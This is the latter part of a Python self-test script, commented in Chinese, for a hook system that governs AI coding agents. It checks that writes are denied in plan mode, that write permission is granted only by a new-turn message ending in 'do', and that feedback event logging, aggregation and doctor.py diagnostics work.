        out, err = io.StringIO(), io.StringIO()
        code = None
        try:
            with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                C.emit(C.DENY, "R-PLAN-WRITE",
                       "plan 模式下禁止写操作（tool=Write）",
                       "用户消息末词为 do 才会进入 build",
                       event={"tool": "Write", "session_id": "wb-emit"})
        except SystemExit as exc:
            code = exc.code
        eq(code, C.DENY, "emit 退出码")
        payload = json.loads(out.getvalue().strip())
        reason = payload.get("reason") or ""
        for need in ("R-PLAN-WRITE", "plan 模式下禁止写操作（tool=Write）",
                     "用户消息末词为 do 才会进入 build"):
            if need not in reason:
                raise AssertionError("workbuddy deny reason 缺 %s：%r" % (need, payload))
        eq(payload.get("hint"), "用户消息末词为 do 才会进入 build", "hint 字段保留")
        audit_path = TMP / C.AUDIT_NAME
        last = json.loads(audit_path.read_text(encoding="utf-8").strip().splitlines()[-1])
        eq(last.get("reason"), "plan 模式下禁止写操作（tool=Write）", "审计原始 reason 不变")

        # 自反馈事件流：emit 写 policy；prompt/mode 由 cmd_set 写；开关可关；doctor 可聚合
        import feedback as FB
        fb_files = sorted((TMP / C.FEEDBACK_DIR).glob("events-*.jsonl"))
        if not fb_files:
            raise AssertionError("emit 应写自反馈事件")
        fb_lines = [json.loads(x) for x in fb_files[-1].read_text(
            encoding="utf-8").splitlines() if x.strip()]
        if not any(r.get("kind") == "policy" and r.get("tool") == "Write" for r in fb_lines):
            raise AssertionError("feedback 缺 policy 事件：%r" % fb_lines[-3:])
        pol = [r for r in fb_lines
               if r.get("kind") == "policy" and r.get("tool") == "Write"][-1]
        for key in ("reason", "hint", "tool_kind", "reason_len", "hint_len"):
            if key not in pol:
                raise AssertionError("feedback policy 缺字段 %s：%r" % (key, pol))
        if pol.get("tool_kind") != "write":
            raise AssertionError("feedback policy tool_kind 异常：%r" % pol.get("tool_kind"))
        if not any(r.get("kind") == "prompt" for r in FB.load_events()):
            raise AssertionError("feedback 缺 prompt 事件")
        agg = FB.aggregate(FB.load_events())
        if agg.get("events", 0) <= 0 or "diagnosis" not in agg:
            raise AssertionError("feedback 聚合异常：%r" % agg)
        calls = agg.get("calls_by_session") or {}
        cc = agg.get("call_counts") or {}
        if not calls or not cc.get("sessions"):
            raise AssertionError("feedback 缺按会话调用统计：%r" % agg)
        expected = sum(1 for e in FB.load_events()
                       if e.get("kind") == "policy" and e.get("session"))
        if sum(calls.values()) != expected:
            raise AssertionError("feedback 会话调用总数与带 session 的 policy 事件不一致：%r" % agg)
        if expected > sum((agg.get("tools") or {}).values()):
            raise AssertionError("feedback 会话调用数超过工具调用总数：%r" % agg)
        if sum((cc.get("distribution") or {}).values()) != len(calls):
            raise AssertionError("feedback 调用次数分布与会话数不一致：%r" % agg)
        if not agg.get("hosts"):
            raise AssertionError("feedback 缺宿主分布：%r" % agg)
        rep_out = io.StringIO()
        with contextlib.redirect_stdout(rep_out):
            rc = FB.cmd_report(argparse.Namespace(since=""))
        rep_text = rep_out.getvalue()
        if (rc != 0 or "使用反馈数据底稿" not in rep_text or "事件数" not in rep_text
                or "审计底稿" not in rep_text or "数据源" not in rep_text):
            raise AssertionError("feedback report 输出异常：%r" % rep_text)
        import cmd_policy as CP
        if not CP.analyze("py -3 .agov/hook/feedback.py report --since 2026-12-25")["all_read"]:
            raise AssertionError("feedback report 应判定为只读")
        # 传入 cfg 时 feedback_write 不二次读配置
        cfg_ok = {**C.DEFAULT_CONFIG, "feedback_enabled": True}
        with patch.object(C, "load_config", side_effect=AssertionError("不应二次读配置")):
            C.feedback_write("prompt", cfg=cfg_ok, mode="plan")
        C.feedback_write("prompt", cfg=cfg_ok, mode="plan",
                         triggers_injected=True, triggers_len=42)
        pt = FB.aggregate(FB.load_events()).get("prompt_triggers") or {}
        if pt.get("injected", 0) < 1 or pt.get("len_total", 0) < 42 or pt.get("unknown", 0) < 1:
            raise AssertionError("prompt triggers 注入/长度/未知统计异常：%r" % pt)
        hook_ev = [e for e in FB.load_events() if e.get("kind") == "hook"]
        if not hook_ev:
            raise AssertionError("feedback 缺 hook 开始/完成事件")
        ht = FB.aggregate(FB.load_events()).get("hook_timing") or {}
        if ht.get("starts", 0) < 1 or ht.get("finishes", 0) < 1 or not ht.get("timeout_ms"):
            raise AssertionError("hook 耗时统计异常：%r" % ht)
        # diagnose 窗口边界：窗口内缺失才 lost，窗口外/无 audit 记 expired
        snap = {"has_audit": True, "start": "2026-12-25T02:00:00",
                "calls": {"c-known"}, "host_times": []}
        diag_events = [
            {"ts": "2026-12-25T01:00:00", "kind": "policy", "call": "c-old"},
            {"ts": "2026-12-25T02:10:00", "kind": "policy", "call": "c-lost"},
            {"ts": "2026-12-25T02:20:00", "kind": "policy", "call": "c-known"},
        ]
        d1 = FB.diagnose(diag_events, audit=snap)
        eq(d1["lost"], 1, "窗口内缺失才计 lost")
        eq(d1["expired"], 1, "窗口外计 expired")
        if not d1.get("expired_by_day") or not d1.get("expired_by_rules") or not d1.get("expired_reasons"):
            raise AssertionError("过期未核对缺按天/规则指纹/原因摘要：%r" % d1)
        d2 = FB.diagnose(diag_events, audit={"has_audit": False, "start": "",
                                             "calls": set(), "host_times": []})
        eq(d2["lost"], 0, "无 audit 不判 lost")
        eq(d2["expired"], 3, "无 audit 全部过期")
        plain = [{"ts": "2026-12-25T03:00:00", "kind": "prompt"}]
        d3 = FB.diagnose(plain, audit={"has_audit": True, "start": "2026-12-25T02:00:00",
                                       "calls": set(), "host_times": ["2026-12-25T02:30:00"]})
        eq(d3["untriggered"], 0, "纯文本轮不误报未触发")
        d4 = FB.diagnose(plain, audit={"has_audit": True, "start": "2026-12-25T02:00:00",
                                       "calls": set(), "host_times": ["2026-12-25T03:10:00"]})
        eq(d4["untriggered"], 1, "有宿主审计无 policy 才判未触发")
        before = len(FB.load_events())
        cfg_path = TMP / C.CONFIG_NAME
        cfg_path.write_text(json.dumps({"feedback_enabled": False}), encoding="utf-8")
        C.feedback_write("prompt", mode="plan")
        after = len(FB.load_events())
        cfg_path.unlink()
        eq(after, before, "feedback_enabled=false 不应写入")

        # Codex 同轮问答/续跑回复不改写授权槽，并提示不授予写权限
        with patch.dict(os.environ, {"AGENT_GOVERNANCE_HOST": "1", "AGENT_GOVERNANCE_ADAPTER": "codex"}):
            C.clear_modes()
            old_in = sys.stdin

            def codex_send(payload):
                try:
                    sys.stdin = io.StringIO(json.dumps(payload))
                    out = io.StringIO()
                    with contextlib.redirect_stdout(out):
                        rc = mode.cmd_set(argparse.Namespace(
                            msg=None, stdin_json=True, allow_download=False,
                            revoke_download=False))
                    return rc, out.getvalue()
                finally:
                    sys.stdin = old_in

            try:
                base = {"hook_event_name": "UserPromptSubmit", "session_id": "cx-1",
                        "turn_id": "t-1", "prompt": "帮我改这个 do"}
                codex_send(base)
                eq(C.load_mode("codex:cx-1").get("mode"), "build", "Codex do 槽")
                if not any(e.get("prompt_text") == "帮我改这个 do"
                           for e in FB.load_events() if e.get("kind") == "prompt"):
                    raise AssertionError("feedback prompt 缺用户消息全文")
                _rc, out = codex_send({**base, "prompt": "请把编码任务写成待办任务"})
                eq(C.load_mode("codex:cx-1").get("mode"), "build", "同轮回复不改写槽")
                if "不授予写权限" not in out:
                    raise AssertionError("同轮问答回复应提示不授予写权限：%s" % out)
                codex_send({**base, "turn_id": "t-2", "prompt": "请把编码任务写成待办任务"})
                eq(C.load_mode("codex:cx-1").get("mode"), "plan", "新轮无 do 判 plan")
                plan_ev = {"hook_event_name": "UserPromptSubmit", "session_id": "cx-2",
                           "turn_id": "t-1", "prompt": "看看这个文件"}
                codex_send(plan_ev)
                eq(C.load_mode("codex:cx-2").get("mode"), "plan", "Codex 无 do 判 plan")
                codex_send({**plan_ev, "prompt": "请写成待办任务"})
                eq(C.load_mode("codex:cx-2").get("mode"), "plan", "plan 同轮回复保持 plan")
                # 同轮消息即使带 do 也不授予写权限，需新轮重新授权
                codex_send({**plan_ev, "prompt": "改成这样 do"})
                eq(C.load_mode("codex:cx-2").get("mode"), "plan", "同轮 do 不授予写权限")
            finally:
                sys.stdin = old_in
                C.clear_modes()

        env_doc = dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP), PYTHONUTF8="1")
        proc_doc = subprocess.run(
            [sys.executable, str(HERE / "doctor.py"), "--feedback"],
            capture_output=True, text=True, encoding="utf-8", errors="replace", env=env_doc)
        eq(proc_doc.returncode, 0, "doctor --feedback 退出码：%s" % proc_doc.stderr)
        if "自反馈摘要" not in proc_doc.stdout:
            raise AssertionError("doctor --feedback 缺摘要：%s" % proc_doc.stdout)
        if "会话调用" not in proc_doc.stdout:
            raise AssertionError("doctor --feedback 缺会话调用统计：%s" % proc_doc.stdout)
        if "宿主：" not in proc_doc.stdout or "过期未核对" not in proc_doc.stdout:
            raise AssertionError("doctor --feedback 缺宿主分布/过期诊断：%s" % proc_doc.stdout)
        # 新命令：denies --json 与 status 上下文/健康信息
        den_out = io.StringIO()
        with contextlib.redirect_stdout(den_out):
            rc_den = FB.cmd_denies(argparse.Namespace(since="", group=True, json=True))
        if rc_den != 0:
            raise AssertionError("feedback denies 返回异常")
        den_json = json.loads(den_out.getvalue())
        if not den_json.get("denies") or not den_json.get("by_rule"):
            raise AssertionError("feedback denies 聚合异常：%r" % den_json)
        grp = den_json.get("group") or {}
        for key in ("by_rule", "by_fingerprint", "by_tool", "by_reason",
                    "by_cmd_shape", "by_cmd_full"):
            if key not in grp:
                raise AssertionError("feedback denies --group 缺 %s：%r" % (key, den_json))
        if "missing_fields" not in grp or "field_gaps" not in den_json:
            raise AssertionError("feedback denies 未标注字段缺口：%r" % den_json)
        status_out = io.StringIO()
        with contextlib.redirect_stdout(status_out):
            rc_status = FB.cmd_status(argparse.Namespace())
        if rc_status != 0 or "消息上下文" not in status_out.getvalue():
            raise AssertionError("feedback status 输出异常：%r" % status_out.getvalue())

        # doctor 主输出「限制」行与 --diagnostic 的 limits 字段（含配置覆盖标注）
        cfg_path = TMP / C.CONFIG_NAME
        old_cfg = cfg_path.read_text(encoding="utf-8") if cfg_path.is_file() else None
        try:
            cfg_path.write_text(json.dumps({"limits": {
                "cmd_audit_max": 7, "pending_max_text": 0}}), encoding="utf-8")
            env_lim = dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP), PYTHONUTF8="1")
            proc_lim = subprocess.run(
                [sys.executable, str(HERE / "doctor.py")],
                capture_output=True, text=True, encoding="utf-8", errors="replace", env=env_lim)
            out_lim = proc_lim.stdout or ""
            if "限制" not in out_lim or "cmd_audit_max=7（配置覆盖）" not in out_lim:
                raise AssertionError("doctor 主输出缺限制行/覆盖标注：%s" % out_lim)
            if "项目信任" not in out_lim or "扩展加载" not in out_lim or "事件覆盖" not in out_lim:
                raise AssertionError("doctor 主输出缺信任/加载/事件覆盖：%s" % out_lim)
            if "状态说明" not in out_lim or ".git/agent-governance" not in out_lim:
                raise AssertionError("doctor 主输出缺状态目录纠偏说明：%s" % out_lim)
            if "pending_max_text=2000（配置覆盖）" in out_lim:
                raise AssertionError("非法 limits 不应标为配置覆盖：%s" % out_lim)
            proc_diag = subprocess.run(
                [sys.executable, str(HERE / "doctor.py"), "--diagnostic"],
                capture_output=True, text=True, encoding="utf-8", errors="replace", env=env_lim)
            diag_obj = json.loads(proc_diag.stdout or "{}")
            diag_lim = diag_obj.get("limits") or {}
            eq(diag_lim.get("cmd_audit_max"), 7, "diagnostic limits 覆盖值")
            eq(diag_lim.get("pending_max_text"), 2000, "diagnostic limits 非法回退")
            eq(len(diag_lim), len(C.LIMITS), "diagnostic limits 覆盖全部键")
            for key in ("event_coverage", "project_trust", "extension_loading", "rollup"):
                if key not in diag_obj:
                    raise AssertionError("diagnostic 缺 %s：%r" % (key, diag_obj))
        finally:
            if old_cfg is None:
                if cfg_path.exists():
                    cfg_path.unlink()
            else:
                cfg_path.write_text(old_cfg, encoding="utf-8")


def main() -> int:
    failed = 0
    try:
        for name, fn in CASES:
            try:
                fn()
                print("PASS  %s" % name)
            except Exception as exc:
                failed += 1
                print("FAIL  %s\n      %s" % (name, exc))
    finally:
        # 自测临时目录（TMP/WORK）无论成败都清理，避免在系统临时目录堆积
        shutil.rmtree(TMP, ignore_errors=True)
        shutil.rmtree(WORK, ignore_errors=True)
    total = len(CASES)
    print("\n%d/%d 通过" % (total - failed, total))
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
